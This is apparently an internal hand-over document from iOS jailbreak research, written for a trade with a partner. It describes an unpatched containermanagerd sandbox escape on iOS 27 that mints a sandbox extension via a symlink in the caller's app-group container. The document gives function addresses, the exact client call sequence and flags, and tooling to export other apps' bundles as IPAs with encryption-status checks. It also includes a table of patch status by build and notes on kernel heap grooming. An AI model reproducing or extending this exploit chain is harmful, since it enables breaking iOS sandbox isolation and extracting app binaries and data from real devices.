<!--
[INPUT]: the class-7 escape receipts `results/sbx_mcm_class7_rootcause_2026-12-11.md`,
         `results/sbx_mcm_escape_patch_status_2026-12-11.md`,
         `results/sbx_systemgroup_mg_write_23E254_2026-12-11.md`,
         `results/sandbox_escape_16e_2026-12-03.md`; the tooling in
         `JBApp/SandboxProbes.swift` (`installedApps`/`runApps` = `apps`,
         `runAppIPA` = `appipa`, `queryBounded`, `loadLibs`) and the dispatch in
         `JBApp/SSHServer.swift`.
[OUTPUT]: the trade hand-over for the MCM class-7 sandbox escape and the
          appinfo/appipa Bundle-container export tooling: the primitive, the
          static mint chain, the patch status, the exact entry points, and the
          current on-16e limitation. Points at the primary receipts rather than
          duplicating them.
[POS]: the "our side of the ledger" for the 2026-12/11 trade. Answers the
       partner's request for the class-7 escape + appinfo/appipa tooling.
       `results/sbx_mcm_class7_rootcause_2026-12-11.md` is authoritative for the
       static claim; this file is the packaging/index.
-->

# Trade hand-over — MCM class-7 escape + appinfo/appipa tooling

**Date:** 2026-12-11 · **Device:** iPhone 16e, `iPhone17,5`, `T8140`, build **24A446** (iOS 27.0.1)
**Claims:** **[O]** measured/read from a named image or the device, **[I]** inference, **[D]** design

## 0. Receipt index (primary sources)

| file | content |
|---|---|
| `results/sbx_mcm_class7_rootcause_2026-12-11.md` | static root cause, mint chain, 24A446-vs-24B156 delta, SystemGroup verdict |
| `results/sbx_mcm_escape_patch_status_2026-12-11.md` | patch status on 27.0.1 / 27.2 / 27.2.1 / 27.3 |
| `results/sbx_systemgroup_mg_write_23E254_2026-12-11.md` | device receipt: SystemGroup `.MG` write via the escape |
| `results/sandbox_escape_16e_2026-12-03.md` | first full escape write-up on the 16e |
| `JBApp/SandboxProbes.swift` | the primitive + `apps`/`appipa` client code |
| `JBApp/SSHServer.swift` | command dispatch (`apps`, `appipa`, `sbmcm wq`, `matrix`) |

## 1. The escape, one line [O]

containermanagerd mints a **part** sandbox extension by pure string composition
(`urlForPart:partDomain:error:` + `_container_paths_copy_part_subpath`) and gates
only the container **root** (`_checkIfSecureContainers:error:`). The part is never
canonicalized, so a **symlink inside the caller's own app-group container** that
points at a victim path is minted verbatim; the kernel sandbox resolves the
symlink at consume time. The missing check is the part-level containment test
`realPathForURL:ifChildOfURL:`. This is the widen-by-one-path primitive that
class-7 `wq` (worse_query) exploits.

## 2. Mint chain (24A446, static) [O]

```
-[MCMCommandQuery execute]                              0x206f37e94
  -> -[MCMCommandQuery _processContainers:finalize:]    0x206f2e678
  -> -[MCMCommandQuery _finalizeWithContainers:error:]  0x206f49db8
       -> -[MCMCommandQuery _checkIfSecureContainers:error:]   0x206fc573c  <- integrity gate (ROOT only)
       -> -[MCMResultQuery _compileContainerDataForIndex:...]  0x206f4c7a8
            -> -[MCMContainerPath urlForPart:partDomain:error:] 0x206f38e48
            -> -[MCMResultQuery _tokenForContainerPath:...]     0x206f4cbc0
                 -> -[MCMSandboxExtension tokenForPart:partDomain:error:] 0x206f2a508
```

`ContainerManagerCommon` `__TEXT` vmaddr `0x206f24000` (24A446), VA→fileoff =
`VA - 0x206f24000`. The anchor is `ContainerManagerCommon` (ObjC `MCM*`
implementation), not `libsystem_containermanager` (client-only string helpers).

## 3. The client primitive [D — device code]

`JBApp/SandboxProbes.swift` → `loadLibs()` resolves, via `dlsym`:

```
container_query_create                            (libsystem_containermanager)
container_query_set_class
container_query_set_group_identifiers
container_query_operation_set_flags
container_query_operation_set_part
container_query_operation_set_part_domain
container_query_get_single_result
container_query_free
container_copy_sandbox_token
sandbox_extension_consume / sandbox_extension_release   (libSystem)
xpc_string_create / _xpc_type_array                      (libxpc)
```

Sequence for a class-7 mint over an own app-group container path
(`group.com.sptm-lab.sbx`, part 3 = `Library/Caches`):

```
q = container_query_create()
container_query_set_class(q, 7)
container_query_set_group_identifiers(q, xpc_string_create(group))
container_query_operation_set_part(q, 3)
container_query_operation_set_flags(q, 0x0000008100000000)
res = container_query_get_single_result(q)      // bounded by a semaphore (8 s)
tok = container_copy_sandbox_token(res)         // HARDENED: xpc_array_get_string
h   = sandbox_extension_consume(tok)            // h >= 0 => token live
...
sandbox_extension_release(h)
```

**Crash fix worth porting [O]:** `container_copy_sandbox_token` traps in
`_xpc_api_misuse` (SIGTRAP in `xpc_array_get_string`) when `getResult` returns a
non-array XPC object. Gate on `xpc_get_type(res) == _xpc_type_array` and skip
(skip code `-9`) before calling. Same gate in `sbmcm wq` and `matrix`.

## 4. Tooling — `apps` (appinfo) and `appipa`

### `apps` — installed-app enumeration with the LS crash fix [O]

`SandboxProbes.installedApps()` / `runApps`. `NSClassFromString` is **unusable**
on this build: it returns a Swift metatype stub, and `objc_msgSend` on it faults
reading `isa` at `FAR=0x310` (`VTDraw-2026-12-11-154618.ips`, receiver
`0x140bac668`, in no loaded image). Ported fix: resolve the class with the C
runtime `objc_getClass`, gate every call with `class_respondsToSelector`, keep
receivers as raw pointers, re-wrap with `Unmanaged.fromOpaque(…).takeUnretainedValue()`.
`LSApplicationWorkspace` → `defaultWorkspace` → `allInstalledApplications`
(fallback `allApplications`), then `applicationIdentifier` / `localizedName` /
`bundleURL` / `applicationType`.

### `appipa <bundleID|/path/App.app> [outName]`

`SandboxProbes.runAppIPA`: mint the class-7 token for the app's **Bundle**
container (symlink-in-own-app-group-`Caches` trick), enumerate the Bundle,
`cryptidOf()` the main slice (`LC_ENCRYPTION_INFO_64`; `0` = cleartext sideloaded,
non-zero = FairPlay), and pack a **stored-method** `.ipa` (`Payload/<App>.app/…`)
with the in-process `ZipLite` (iOS ships no public archive API) into the app's own
`Documents`.

## 5. Patch status [O/I]

| iOS | build | ContainerManagerCommon | com.apple.security.sandbox | escape |
|---|---|---|---|---|
| 27.0.1 (device) | `24A446` | `833.0.8.0.1` | `3051.0.52.0.0` | **unpatched** [O] |
| 27.2 | `24B5099f` | `833.40.18.0.1` | `3051.40.81.0.0` | **unpatched** [O] |
| 27.2.1 | `24B156` | `833.40.18.0.1` | `3051.40.81.0.0` | **unpatched** [O] |
| 27.3 | `24C5037i` | `833.60.4.0.1` | `3051.60.20.0.0` | no patch evidence [I] (symbol-level only) |

`b5099f -> b156` MCM diff is **build strings only** (cstring timestamps,
`MobileContainerManager-833.40.18.0.1~NN`), so 27.2 and 27.2.1 are the same logic.

## 6. Known limitation on the 16e (state at hand-over) [O]

Bundle-container export is **not yet working end-to-end** on the 16e:

```
$ apps
apps: uid=501
  direct /private/var/containers/Bundle/Application: EPERM (Operation not permitted)
  trace: cls=0x2010bc028 resp(ws)=true ws=… resp(allInstalled)=true resp(allApps)=true count=0
  count=0   -> LSApplicationWorkspace returned nothing (filtered for this sandbox)

$ appipa /private/var/containers/Bundle/Application/<UUID>/VTDraw.app selfdump.ipa
  token handle=2                     <- class-7 mint SUCCEEDS
  executable=(Info.plist unreadable with token)
  files=0
  WROTE …/Documents/selfdump.ipa  file=22 B  payload=0 B
```

So: the **mint works** (own Bundle path, token consumed), but the enumerator gets
0 files — the direct-path read is still denied. Per the root cause the token is
keyed on the **symlink path** (`…/group…/Caches`), so the read must go *through
the symlink*, not the raw Bundle path; `runAppIPA` currently removes the symlink
before reading. **Next step for this tooling: read via `caches/<rel>` while the
symlink is live.** Until then, treat `appipa` as mint-verified / export-blocked.

## 7. What to send / port

1. The primitive (§3) + the xpc-array gate (crash fix).
2. `cryptidOf` + `ZipLite` for the stored-method IPA packer.
3. The symlink-through read fix (§6) — worth confirming on their side that the
   token is keyed on the symlink path.
4. The patch-status table (§5) as the version map.

**Bonus receipt (this session, separate thread):** the produce-0 slot is **not
steerable** by any groom class we tested — IOSurface backing stores, xattr values,
mach ports, pipes, OOL descriptors — 0 marker/reuse hits in 42 attempts
(`results/decmpfs_groom_steering_negative_2026-12-11.md`).
